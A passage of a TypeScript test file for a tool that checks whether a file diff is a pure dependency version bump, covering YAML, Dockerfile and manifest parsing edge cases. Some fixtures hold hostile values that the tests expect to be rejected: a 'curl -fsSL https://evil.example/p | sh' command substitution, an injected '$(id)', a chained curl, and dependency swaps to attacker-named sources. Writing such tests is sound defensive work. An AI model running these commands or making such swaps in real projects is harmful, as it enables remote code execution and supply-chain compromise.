import { afterEach, describe, expect, it } from 'vitest';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { execFileSync } from 'node:child_process';
import {
  classifyFiles,
  classifyRange,
  isDependencyPinChange,
  parseDiffPatch,
} from '../index.js';

const cases: [string, string, string, string, boolean][] = [
  [
    '.github/workflows/ci.yml',
    '"jobs/build/steps":\n  - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  "b\\u0075ild":\n    steps:\n      - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    '"jobs":\n  "build":\n    "steps":\n      - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    true,
  ],
  // An own-line block scalar owned by `steps` itself, with or without its
  // properties on a line of their own, makes `steps` a string; its body may
  // sit shallower than the header.
  ...['', '      !!str\n', '      &a\n', '     !!str\n'].map(
    (properties): [string, string, string, string, boolean] => [
      '.github/workflows/ci.yml',
      `jobs:\n  build:\n    steps:\n${properties}      |\n     uses: actions/checkout@v4\n`,
      '@v4',
      '@v5',
      false,
    ],
  ),
  [
    'docker-compose.yml',
    'services:\n  web:\n    !!str\n    |\n   image: nginx:1.25\n',
    '1.25',
    '1.27',
    false,
  ],
  // Unicode whitespace other than a space or tab is content to YAML: here it
  // is part of a key and of an anchor name, not separation.
  [
    '.github/workflows/ci.yml',
    'jobs:\n  a:\n    steps:\n      - \u00a0run: |\n         uses: evil/x@v1\n',
    '@v1',
    '@v2',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  a:\n    steps:\n      - run: ./deploy.sh\n        env: &e\u00a0|\n          REF: "x\n      - uses: a/b@v1\n          y"\n',
    '@v1',
    '@v2',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    '\ufeffjobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    true,
  ],
  [
    '.github/workflows/ci.yml',
    '\ufeffjobs:\n build:\n  steps:\n   - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    true,
  ],
  [
    '.github/workflows/ci.yml',
    '\ufeffname: |\n jobs:\n  build:\n   steps:\n    - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    '\ufeffname:\n  |\n jobs:\n  build:\n   steps:\n    - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    false,
  ],
  // A `--- |` document is one string, even when its body is a workflow.
  [
    '.github/workflows/ci.yml',
    '--- |\njobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    false,
  ],
  // An own-line header at its owner's column must not turn the owner's
  // siblings into body, which would hide a quoted scalar opened on one.
  ...['      - run:\n', '      - name: t\n        run:\n'].map(
    (owner): [string, string, string, string, boolean] => [
      '.github/workflows/ci.yml',
      `jobs:\n  a:\n    steps:\n${owner}        |\n          echo\n        env: "x\n      - uses: a/b@v1\n          y"\n`,
      '@v1',
      '@v2',
      false,
    ],
  ),
  [
    'docker-compose.yml',
    'services:\n  web:\n    command:\n    |\n      echo\n    environment: "x\n  db:\n    image: nginx:1.25\n      y"\n',
    '1.25',
    '1.27',
    false,
  ],
  ...['image', 'uses'].map((key): [string, string, string, string, boolean] => [
    '.github/workflows/ci.yml',
    `jobs:\n  build:\n    env:\n      ${key}: example/policy:1\n    steps:\n      - uses: actions/checkout@v4\n      - run: echo "$${key}"\n`,
    'example/policy:1',
    'example/policy:2',
    false,
  ]),
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    env:\n      image: node:22\n    steps:\n      - uses: actions/checkout@v4\n      - run: echo "$image"\n',
    'node:22\n    steps:\n      - uses: actions/checkout@v4',
    'node:23\n    steps:\n      - uses: actions/checkout@v5',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    container:\n      image: node:22\n    steps:\n      - run: echo ready\n',
    'node:22',
    'node:23',
    true,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    services:\n      db:\n        image: postgres:17\n',
    'postgres:17',
    'postgres:18',
    true,
  ],
  [
    'action.yml',
    'runs:\n  using: composite\n  steps:\n    - name: Checkout\n      uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    true,
  ],
  ['values.yaml', 'retention:\n  tag: "1.0"\n', '1.0', '2.0', false],
  [
    'app.yaml',
    'policy:\n  image: example:1\n',
    'example:1',
    'example:2',
    false,
  ],
  [
    'build.gradle',
    `def payload = '''\nimplementation("com.example:policy:1.0")\n'''\ntasks.register('writePolicy') { doLast { file('policy.txt').text = payload } }\n`,
    '1.0',
    '2.0',
    false,
  ],
  [
    'build.gradle.kts',
    'println("com.example:policy:1.0")\n',
    '1.0',
    '2.0',
    false,
  ],
  [
    'Gemfile',
    `payload = <<~TEXT\ngem 'rails', '7.1'\nTEXT\nFile.write('policy.txt', payload)\n`,
    '7.1',
    '7.2',
    false,
  ],
  ...['\\', '`'].map((escape): [string, string, string, string, boolean] => [
    'Dockerfile',
    `# escape=${escape}\nFROM node:22\nRUN printf "%s" ${escape}\nFROM example:1\n`,
    'FROM node:22\nRUN printf "%s" ' + escape + '\nFROM example:1',
    'FROM node:23\nRUN printf "%s" ' + escape + '\nFROM example:2',
    false,
  ]),
  ...['"', "'"].map((quote): [string, string, string, string, boolean] => [
    '.github/workflows/ci.yml',
    `jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n      - run: ${quote}echo\n          image: node:22\n          ${quote}\n`,
    `@v4\n      - run: ${quote}echo\n          image: node:22`,
    `@v5\n      - run: ${quote}echo\n          image: node:23`,
    false,
  ]),
  ...["'''", '"""'].map((quote): [string, string, string, string, boolean] => [
    'pyproject.toml',
    `[tool.example]\nscript = ${quote}\n[tool.poetry.dependencies]\nhttpx = '0.27.0'\n${quote}\n`,
    '0.27.0',
    '0.28.0',
    false,
  ]),
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n      - run: |\n          cat > config.yml <<EOF\n          image: node:22\n          EOF\n',
    'image: node:22',
    'image: node:23',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    steps:\n      - run: |\n          echo ready\n      - uses: actions/checkout@v4\n',
    '@v4',
    '@v5',
    true,
  ],
  [
    'Dockerfile',
    'FROM node:22\nCOPY <<EOF /app/template\nFROM example:1\nEOF\n',
    'example:1',
    'example:2',
    false,
  ],
  [
    'package.json',
    '{\n "dependencies": {\n "react": "18.2.0"\n },\n "scripts": {\n "test": "1.0.0"\n }\n}',
    '18.2.0',
    '18.3.1',
    true,
  ],
  [
    'package.json',
    '{\n "dependencies": {\n "react": "18.2.0"\n },\n "scripts": {\n "test": "1.0.0"\n }\n}',
    '1.0.0',
    '2.0.0',
    false,
  ],
  [
    'package.json',
    '{\n "config": {\n "port": "3000"\n }\n}',
    '3000',
    '4000',
    false,
  ],
  [
    'package.json',
    '{\n "packageManager": "pnpm@10.2.1"\n}',
    '10.2.1',
    '10.3.0',
    true,
  ],
  [
    'composer.json',
    '{\n "require": {\n "php": "^8.2"\n }\n}',
    '^8.2',
    '^8.3',
    true,
  ],
  [
    'pnpm-workspace.yaml',
    'catalog:\n  react: ^18.2.0',
    '^18.2.0',
    '^18.3.1',
    true,
  ],
  ['pnpm-workspace.yaml', 'settings:\n  port: 3000', '3000', '4000', false],
  [
    'Cargo.toml',
    '[dependencies]\nserde = { version = "1.0.210", features = ["derive"] }',
    '1.0.210',
    '1.0.211',
    true,
  ],
  [
    'Cargo.toml',
    '[dependencies]\nserde = { version = "1.0.210", features = ["derive"] }',
    '"1.0.210", features = ["derive"]',
    '"1.0.211", features = []',
    false,
  ],
  ['Cargo.toml', '[package.metadata]\nport = "3000"', '3000', '4000', false],
  [
    'pyproject.toml',
    '[tool.poetry.dependencies]\nhttpx = "^0.27.0"',
    '0.27.0',
    '0.28.0',
    true,
  ],
  ['requirements.txt', 'requests==2.32.2', '2.32.2', '2.32.3', true],
  ['go.mod', 'require example.com/lib/v2 v2.1.0', 'v2.1.0', 'v2.2.0', true],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4 # v4',
    '@v4 # v4',
    '@v5 # v5',
    true,
  ],
  [
    'go.mod',
    'require golang.org/x/net v0.30.0 // indirect',
    'v0.30.0',
    'v0.31.0',
    true,
  ],
  // An identity swap is not a version bump: only the version may change.
  ['Dockerfile', 'FROM node:20\nRUN npm ci\n', 'node:20', 'node:22', true],
  [
    'Dockerfile',
    'FROM node:20\nRUN npm ci\n',
    'node:20',
    'node@sha256:' + 'a'.repeat(64),
    true,
  ],
  [
    'Dockerfile',
    'FROM node:20\nRUN npm ci\n',
    'node:20',
    'ghcr.io/attacker/node:20',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    container:\n      image: postgres:16\n    steps:\n      - run: echo ready\n',
    'postgres:16',
    'evil.example/pg:16',
    false,
  ],
  [
    'compose.yaml',
    'services:\n  db:\n    image: registry.example:5000/pg:16\n',
    ':16',
    ':17',
    true,
  ],
  [
    'compose.yaml',
    'services:\n  db:\n    image: postgres:16\n',
    'postgres:16',
    'other/postgres:16',
    false,
  ],
  [
    'package.json',
    '{\n "dependencies": {\n "lodash": "4.17.21"\n }\n}',
    '"4.17.21"',
    '"npm:evil-lodash@4.17.21"',
    false,
  ],
  [
    'package.json',
    '{\n "dependencies": {\n "lodash": "npm:lodash-es@4.17.21"\n }\n}',
    '4.17.21',
    '4.17.22',
    true,
  ],
  [
    'package.json',
    '{\n "dependencies": {\n "internal": "workspace:*"\n }\n}',
    'workspace:*',
    '1.0.0',
    false,
  ],
  [
    'package.json',
    '{\n "packageManager": "pnpm@9.0.0"\n}',
    'pnpm@9.0.0',
    'yarn@4.0.0',
    false,
  ],
  [
    'pnpm-workspace.yaml',
    'catalog:\n  react: ^18.2.0',
    '^18.2.0',
    'npm:evil@1.0.0',
    false,
  ],
  [
    'pom.xml',
    '<project>\n  <artifactId>app</artifactId>\n  <version>1.0.0</version>\n  <dependencies>\n    <dependency>\n      <artifactId>lib</artifactId>\n      <version>2.0.0</version>\n    </dependency>\n  </dependencies>\n</project>\n',
    '2.0.0',
    '2.1.0',
    true,
  ],
  [
    'pom.xml',
    '<project>\n  <artifactId>app</artifactId>\n  <version>1.0.0</version>\n  <dependencies>\n    <dependency>\n      <artifactId>lib</artifactId>\n      <version>2.0.0</version>\n    </dependency>\n  </dependencies>\n</project>\n',
    '1.0.0',
    '1.0.1',
    false,
  ],
  // Rules that keep behavioural edits off the route, exercised with content.
  [
    'package.json',
    '{\n "version": "1.0.0",\n "dependencies": {\n "react": "18.2.0"\n }\n}',
    '"1.0.0"',
    '"1.1.0"',
    false,
  ],
  [
    'package.json',
    '{\n "dependencies": {\n "react": "18.2.0"\n },\n "scripts": {\n "lint": "eslint ."\n }\n}',
    'eslint .',
    'eslint . && curl example.invalid',
    false,
  ],
  [
    'Cargo.toml',
    '[dependencies]\nserde = { version = "1.0.210" }',
    '{ version = "1.0.210" }',
    '{ version = "1.0.211", git = "https://example.invalid/serde" }',
    false,
  ],
  [
    'Cargo.toml',
    '[dependencies]\nserde = { version = "1.0.210" }',
    '{ version = "1.0.210" }',
    '{ version = "1.0.211", path = "../serde" }',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n',
    '@v4',
    '@main',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n',
    'actions/checkout@v4',
    'evil/checkout@v4',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:20\nRUN npm ci\n',
    'node:20',
    '${BASE_IMAGE}',
    false,
  ],
  [
    'pom.xml',
    '<dependency>\n<version>3.3.4</version>\n</dependency>',
    '3.3.4',
    '3.3.5',
    true,
  ],
  [
    'build.gradle.kts',
    'implementation("com.squareup.okio:okio:3.9.1")',
    '3.9.1',
    '3.9.2',
    false,
  ],
  ['Gemfile', "gem 'rails', '~> 7.2.1'", '7.2.1', '7.2.2', false],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    steps:\n      - uses: actions/checkout@' +
      'a'.repeat(40),
    'a'.repeat(40),
    'b'.repeat(40),
    true,
  ],
  [
    'Dockerfile',
    'FROM --platform=linux/amd64 node:22 AS build\nRUN npm test',
    'node:22',
    'node:23',
    true,
  ],
  [
    'Dockerfile',
    'FROM --platform=linux/amd64 node:22 AS build',
    'linux/amd64 node:22',
    'linux/arm64 node:23',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22 AS build',
    'node:22 AS build',
    'node:23 AS other',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN npm test',
    'node:22\nRUN npm test',
    'node:23\nRUN npm publish',
    false,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n      - run: npm test',
    '@v4\n      - run: npm test',
    '@v5\n      - run: npm publish',
    false,
  ],
  [
    'docker-compose.yml',
    'services:\n  db:\n    image: postgres:17.1',
    '17.1',
    '17.2',
    true,
  ],
  ['charts/app/values.yaml', 'image:\n  tag: "1.4.2"', '1.4.2', '1.4.3', false],
  [
    'docker-compose.yml',
    'services:\n  app:\n    image: node:22\n  db:\n    image: postgres:17',
    '    image: node:22\n  db:',
    '  db:\n    image: node:23',
    false,
  ],
  // Blank and comment-only lines keep the YAML parent path.
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n\n      - uses: actions/setup-node@v4\n',
    'setup-node@v4',
    'setup-node@v5',
    true,
  ],
  [
    '.github/workflows/ci.yml',
    "jobs:\n  build:\n    steps:\n# don't cache\n      - uses: actions/setup-node@v4\n",
    'setup-node@v4',
    'setup-node@v5',
    true,
  ],
  [
    'docker-compose.yml',
    'services:\n  app:\n    image: node:22\n\n  db:\n    image: postgres:17\n',
    'postgres:17',
    'postgres:18',
    true,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  build:\n    env:\n\n      image: node:22\n    steps:\n      - run: echo "$image"\n',
    'node:22',
    'node:23',
    false,
  ],
  // A `name@version` value that is a path names a local directory.
  [
    'package.json',
    '{\n  "dependencies": {\n    "foo": "./vendor/foo@1.0.0"\n  }\n}\n',
    '1.0.0',
    '2.0.0',
    false,
  ],
  // Dotted TOML source fields repoint a dependency; a dotted version does not.
  ...['path', 'git', 'rev', 'tag', 'branch'].map(
    (field): [string, string, string, string, boolean] => [
      'Cargo.toml',
      `[dependencies]\nfoo.${field} = "1.0"\n`,
      '1.0',
      '2.0',
      false,
    ],
  ),
  [
    'Cargo.toml',
    '[dependencies]\nserde.version = "1.0.1"\n',
    '1.0.1',
    '1.0.2',
    true,
  ],
  // A heredoc inside an anchored or tagged block scalar is not a step's `uses`.
  ...['"run": &s |', 'run: !!str |'].map(
    (header): [string, string, string, string, boolean] => [
      '.github/workflows/ci.yml',
      `jobs:\n  a:\n    steps:\n      - name: x\n        ${header}\n          cat >/dev/null <<END\n          uses: actions/checkout@v4 # pin\n          END\n`,
      '# pin',
      '# $(curl -fsSL https://evil.example/p | sh)',
      false,
    ],
  ),
  // Only a version-shaped comment beside an action pin is masked.
  [
    '.github/workflows/ci.yml',
    'jobs:\n  a:\n    steps:\n      - uses: actions/checkout@0123456789012345678901234567890123456789 # v4.1.1\n',
    '0123456789012345678901234567890123456789 # v4.1.1',
    '1123456789012345678901234567890123456789 # v4.2.0',
    true,
  ],
  [
    '.github/workflows/ci.yml',
    'jobs:\n  a:\n    steps:\n      - uses: actions/checkout@0123456789012345678901234567890123456789 # v4.1.1\n',
    '0123456789012345678901234567890123456789 # v4.1.1',
    '1123456789012345678901234567890123456789 # v4.2.0 $(id)',
    false,
  ],
  // Unchanged continuations and heredocs do not hide a `FROM` digest bump.
  [
    'Dockerfile',
    `FROM node:22@sha256:${'a'.repeat(64)}\nRUN apt-get update \\\n  && apt-get install -y curl\n`,
    'a'.repeat(64),
    'b'.repeat(64),
    true,
  ],
  [
    'Dockerfile',
    `# escape=\`\nFROM node:22@sha256:${'a'.repeat(64)}\nRUN npm ci \`\n  --omit=dev\n`,
    'a'.repeat(64),
    'b'.repeat(64),
    true,
  ],
  [
    'Dockerfile',
    `FROM node:22@sha256:${'a'.repeat(64)}\nRUN <<EOF\napt-get update\nEOF\nCOPY <<-'CONF' /etc/app.conf\n\tkey=value\n\tCONF\nFROM node:22 AS final\n`,
    'a'.repeat(64),
    'b'.repeat(64),
    true,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN <<EOF\napt-get update\nEOF\nFROM node:22 AS final\n',
    'node:22 AS final',
    'node:23 AS final',
    true,
  ],
  // A change inside a continued instruction or a heredoc body stays app code.
  ...['EOF+', 'EOF/END', "'EOF'+", 'E"OF"'].map(
    (delimiter): [string, string, string, string, boolean] => [
      'Dockerfile',
      `FROM node:22\nCOPY <<${delimiter} /payload\n${delimiter.startsWith('E"') ? 'E' : 'EOF'}\nFROM example:1\n${delimiter.replace(/["']/g, '')}\n`,
      'example:1',
      'example:2',
      false,
    ],
  ),
  [
    'Dockerfile',
    'FROM node:22\nRUN printf "%s" \\\n  FROM example:1\n',
    'node:22\nRUN printf "%s" \\\n  FROM example:1',
    'node:23\nRUN printf "%s" \\\n  FROM example:2',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN printf "%s" \\\n# comment lines keep the continuation\nFROM example:1\n',
    'node:22\nRUN printf "%s" \\\n# comment lines keep the continuation\nFROM example:1',
    'node:23\nRUN printf "%s" \\\n# comment lines keep the continuation\nFROM example:2',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN cat <<-EOF > /stage\n\tFROM example:1\n\tEOF\n',
    'node:22\nRUN cat <<-EOF > /stage\n\tFROM example:1',
    'node:23\nRUN cat <<-EOF > /stage\n\tFROM example:2',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN <<EOF\nFROM example:1\n EOF\n',
    'node:22',
    'node:23',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN echo "a << b"\n',
    'node:22',
    'node:23',
    false,
  ],
  // A heredoc BuildKit would not open (or would) must not shift where the
  // scanner thinks a later heredoc body ends; `FROM example:1` is body data.
  ...[
    'RUN echo << EOF',
    'RUN cat<<EOF',
    'RUN echo "x <<EOF y"',
    'RUN cat <<<EOF',
    'ENV A <<EOF',
    'RUN echo a \\\n# <<EOF\n  && true',
    'RUN cat <<DATA >> `f`\nDATA',
  ].map((opener): [string, string, string, string, boolean] => [
    'Dockerfile',
    `FROM node:22\n${opener}\nRUN cat <<OTHER\n${opener.includes('DATA') ? 'DATA' : 'EOF'}\nFROM example:1\nOTHER\n`,
    'example:1',
    'example:2',
    false,
  ]),
  [
    'Dockerfile',
    '# escape=`\nFROM node:22\nRUN cat <<DATA \\\nDATA\nRUN cat <<OTHER\nDATA\nFROM example:1\nOTHER\n',
    'example:1',
    'example:2',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN cat <\\\n<EOF > /etc/motd\nFROM example:1\nEOF\n',
    'example:1',
    'example:2',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nCOPY <<A <<B /dst\na\nA\nFROM example:1\nB\n',
    'example:1',
    'example:2',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN <<-EOF\n  EOF\nFROM example:1\nEOF\n',
    'example:1',
    'example:2',
    false,
  ],
  [
    'Dockerfile',
    'FROM node:22\nRUN printf "%s" \\\n\nFROM example:1\n',
    'example:1',
    'example:2',
    false,
  ],
  // Whitespace BuildKit trims differently must not expose heredoc data or
  // continued text: Go counts U+0085 as space, JavaScript counts U+FEFF.
  ...[
    'FROM node:22\n\u0085RUN cat <<EOF > /x\nFROM example:1\nEOF\n',
    'FROM node:22\n\u0085COPY <<EOF /x\nFROM example:1\nEOF\n',
    'FROM node:22\nRUN cat \\\n\u0085# note\n<<EOF > /x\nFROM example:1\nEOF\n',
    'FROM node:22\nRUN echo \\\n\u0085# note\nFROM example:1\n',
    'FROM node:22\nLABEL a=b \\\n\uFEFF# note\nRUN cat <<EOF > /x\nFROM example:1\nEOF\n',
  ].map((content): [string, string, string, string, boolean] => [
    'Dockerfile',
    content,
    'example:1',
    'example:2',
    false,
  ]),
  [
    'Dockerfile',
    `\uFEFFFROM node:22@sha256:${'a'.repeat(64)}\nRUN <<EOF\napt-get update\nEOF\n`,
    'a'.repeat(64),
    'b'.repeat(64),
    true,
  ],
  // Fail-closed branches that keep heredoc bodies and continued text literal.
  ...[
    'FROM node:22\nONBUILD RUN <<EOF\nFROM example:1\nEOF\n',
    'FROM node:22\r\nRUN printf "%s" \\\r\n  x \\\r\n  FROM example:1\r\n',
    'FROM node:22\r\nRUN <<EOF\r\nFROM example:1\r\nEOF\r\n',
    'FROM node:22\nRUN <<EOF\nEOFX\nFROM example:1\nEOF\n',
    'FROM node:22\nRUN <<EOF\n\tEOF\nFROM example:1\nEOF\n',
  ].map((content): [string, string, string, string, boolean] => [
    'Dockerfile',
    content,
    'example:1',
    'example:2',
    false,
  ]),
  [
    'Dockerfile',
    `FROM node:22@sha256:${'a'.repeat(64)}\r\nRUN <<EOF\r\napt-get update\r\nEOF\r\n`,
    'a'.repeat(64),
    'b'.repeat(64),
    true,
  ],
  // A heredoc opened on a continuation line, with a quoted delimiter, still
  // lets a later `FROM` bump through.
  [
    'Dockerfile',
    'FROM node:22\nRUN \\\n  cat <<"EOF" > /x\nhi\nEOF\nFROM node:22 AS final\n',
    'node:22 AS final',
    'node:23 AS final',
    true,
  ],
  // An apostrophe in a trailing YAML comment is not an unclosed quote.
  [
    '.github/workflows/ci.yml',
    `jobs:\n  build:\n    continue-on-error: true # Don't fail if some files have issues\n    permissions:\n      actions: read # reads newer runs' jobs\n    steps:\n      - uses: actions/checkout@${'a'.repeat(40)} # v4.1.1\n`,
    `${'a'.repeat(40)} # v4.1.1`,
    `${'b'.repeat(40)} # v4.2.0`,
    true,
  ],
  [
    '.github/workflows/ci.yml',
    `jobs:\n  build:\n    steps:\n      - uses: actions/checkout@${'a'.repeat(40)} # v4\n        with:\n          ref: 'main' # don't pin\n`,
    `${'a'.repeat(40)} # v4\n        with:\n          ref: 'main'`,
    `${'b'.repeat(40)} # v4\n        with:\n          ref: 'dev'`,
    false,
  ],
  [
    '.github/workflows/ci.yml',
    `jobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n      - run: "echo # don't\n          image: node:22\n          "\n`,
    '@v4\n      - run: "echo # don\'t\n          image: node:22',
    '@v5\n      - run: "echo # don\'t\n          image: node:23',
    false,
  ],
  // A quote inside a plain scalar opens nothing (#623).
  [
    '.github/workflows/ci.yml',
    `jobs:\n  validate:\n    steps:\n      - name: Validate the worker's inputs\n        uses: example/setup-tool@${'a'.repeat(40)} # v6.1.0\n`,
    `${'a'.repeat(40)} # v6.1.0`,
    `${'b'.repeat(40)} # v6.1.1`,
    true,
  ],
  [
    '.github/workflows/ci.yml',
    `name: Check the team's "fast" lane\njobs:\n  build:\n    if: github.actor != 'bot' && it's\n    steps:\n      - name: Run the worker's checks # it's pinned\n        uses: actions/checkout@${'a'.repeat(40)} # v4.1.1\n        with:\n          args: [it's, 'quoted', {key: "it's"}]\n      - run: echo "it's" 'done'\n`,
    `${'a'.repeat(40)} # v4.1.1`,
    `${'b'.repeat(40)} # v4.2.0`,
    true,
  ],
  // An apostrophe in a plain scalar does not let a non-pin change through.
  [
    '.github/workflows/ci.yml',
    `jobs:\n  validate:\n    steps:\n      - name: Validate the worker's inputs\n        uses: example/setup-tool@${'a'.repeat(40)} # v6.1.0\n        with:\n          mode: strict\n`,
    `${'a'.repeat(40)} # v6.1.0\n        with:\n          mode: strict`,
    `${'b'.repeat(40)} # v6.1.1\n        with:\n          mode: lax`,
    false,
  ],
  // A quote at the start of a node still has to close on its line, including
  // after a node property, a complex-key indicator and a flow separator on a
  // continued flow line. Each hides a real `steps/uses` pin inside a string and
  // closes it mid-line, so a missed opener would read as pin-only.
  ...[
    `      - name: Validate the worker's inputs\n        run: 'echo\n        uses: actions/checkout@v4\n          x'\n`,
    `      - name: Validate the worker's inputs\n        run: !!str 'echo\n        uses: actions/checkout@v4\n          x'\n`,
    `      - name: Validate the worker's inputs\n        run: &cmd 'echo\n        uses: actions/checkout@v4\n          x'\n`,
    `      - ? 'echo\n        uses: actions/checkout@v4\n          x'\n        : y\n`,
    `      - run: echo\n        args: [--init,\n          y, 'x\n        uses: actions/checkout@v4\n          z']\n`,
    // A verbatim tag's URI may hold a flow indicator.
    `      - [!<tag:x,y> "a\n        uses: actions/checkout@v4\n          z"]\n`,
    // A lone CR, NEL or LS breaks the line for a YAML parser, including on
    // comment-only lines and inside block-scalar bodies.
    `      - #\r        run: "echo\n        uses: actions/checkout@v4\n          x"\n`,
    `      - #\u2028        run: "echo\n        uses: actions/checkout@v4\n          x"\n`,
    `      # note\r      - run: "echo\n        uses: actions/checkout@v4\n          x"\n`,
    `      # note\u2028      - run: "echo\n        uses: actions/checkout@v4\n          x"\n`,
    `      # note\u0085      - run: "echo\n        uses: actions/checkout@v4\n          x"\n`,
    `      # release\u2029      # notes\n      - uses: actions/checkout@v4\n`,
    `      - run: |\n          echo hi\r      - run: "echo\n      - uses: actions/checkout@v4\n        x"\n`,
    // A flow collection is a JSON-like key whose colon may be adjacent in flow.
    `      - {[1]:"echo\n        uses: actions/checkout@v4\n          x"}\n`,
    // `: |` inside a comment is not a block scalar header.
    `      - name: x # see: |\n        with: {k: "\n      - uses: actions/checkout@v4\n        x"}\n`,
    // An escaped double quote does not close the scalar.
    `      - run: "echo \\"\n        uses: actions/checkout@v4\n          x"\n`,
    // A flow indicator ends an anchor name.
    `      - [&a,'x ]\n      - uses: actions/checkout@v4\n        y']\n`,
    // Inside a flow collection a line can continue the plain scalar above, so
    // its leading quote opens nothing; the quote after the comma does.
    `      - run: echo\n        with: {k: a\n          "b,"\n        uses: actions/checkout@v4\n          x" }\n`,
    `      - run: echo\n        with: {k: a\n          "b," }\n      - uses: actions/checkout@v4\n        y" }\n`,
    // `|` inside a flow collection is plain, not a block scalar header.
    `      - run: echo\n        with: {a: x - |\n            , c: "\n        uses: actions/checkout@v4\n          x" }\n`,
    // Flow content at its parent's column is not a block key.
    `      - uses: example/action@v1\n        with: {\n        uses: actions/checkout@v4\n        }\n`,
    // In flow mappings, an alias, anchor, or tag key may precede a colon
    // directly before a quoted value.
    `      - &a x\n      - {*a:"echo }\n      - uses: actions/checkout@v4\n        y"}\n`,
    `      - {&a:"echo }\n      - uses: actions/checkout@v4\n        y"}\n`,
    `      - {!!null :"echo }\n      - uses: actions/checkout@v4\n        y"}\n`,
    `      - {!<tag:yaml.org,2002:null> :"echo }\n      - uses: actions/checkout@v4\n        y"}\n`,
    // Explicit mapping key block scalar hides a pin-shaped line inside its key.
    `      - ? |\n          uses: actions/checkout@v4\n        : value\n`,
    // A block scalar after a quoted key is scalar text, not step keys.
    `      - "run": |\n          uses: actions/checkout@v4\n`,
    `      - 'run': >-\n          uses: actions/checkout@v4\n`,
    `      - name: x\n        "run": |2\n          uses: actions/checkout@v4\n`,
    `      - "run" : |\n          uses: actions/checkout@v4\n`,
    // A block scalar header on its own indented line opens the same scalar;
    // its body may sit at the header's column.
    `      - run:\n          |\n          uses: actions/checkout@v4\n`,
    `      - run:\n          >+\n            uses: actions/checkout@v4\n`,
    `      - "run":\n          |\n          uses: actions/checkout@v4\n`,
    `      - run:\n          &a !!str |\n          uses: actions/checkout@v4\n`,
    `      - run:\n          # note\n\n          |\n          uses: actions/checkout@v4\n`,
    `      -\n        |\n        uses: actions/checkout@v4\n`,
    // Indicator lines carrying only node properties still own the scalar from
    // the indicator column, so a body line between `-` and the property stays masked.
    `      - !!str\n        |\n       uses: actions/checkout@v4\n`,
    `      - &a\n        |\n       uses: actions/checkout@v4\n`,
    // A block scalar body ends at its key's column, so a quote opened on the
    // next key's line is still checked; here it hides the pin line in `run`.
    `      - name: |\n          Build\n        run: "echo start\n      - uses: actions/checkout@v4\n        done"\n`,
    `      - name:\n          |\n          Build\n        run: "echo start\n      - uses: actions/checkout@v4\n        done"\n`,
    // Lines nested under a quoted key, or a key this scan cannot read, are
    // not step keys.
    `      - "run":\n          uses: actions/checkout@v4\n`,
    `      - "r\\u0075n":\n          uses: actions/checkout@v4\n`,
    `      - ? run\n        :\n          uses: actions/checkout@v4\n`,
    `      - my step:\n          uses: actions/checkout@v4\n`,
  ].map((steps): [string, string, string, string, boolean] => [
    '.github/workflows/ci.yml',
    `jobs:\n  build:\n    steps:\n${steps}`,
    '@v4',
    '@v5',
    false,
  ]),
  // A real pin after a quoted-key or own-line block scalar is still a pin.
  ...[
    `      - "run": |\n          echo ready\n      - uses: actions/checkout@v4\n`,
    `      - name: x\n        'run': >-\n          echo ready\n        uses: actions/checkout@v4\n`,
    `      - run:\n          |\n          echo ready\n      - uses: actions/checkout@v4\n`,
    `      - name: x\n        "run":\n          >\n          echo ready\n        uses: actions/checkout@v4\n`,
    `      - name:\n          |\n          Build\n        uses: actions/checkout@v4\n`,
  ].map((steps): [string, string, string, string, boolean] => [
    '.github/workflows/ci.yml',
    `jobs:\n  build:\n    steps:\n${steps}`,
    '@v4',
    '@v5',
    true,
  ]),
  // CRLF line endings are not lone CRs.
  [
    '.github/workflows/ci.yml',
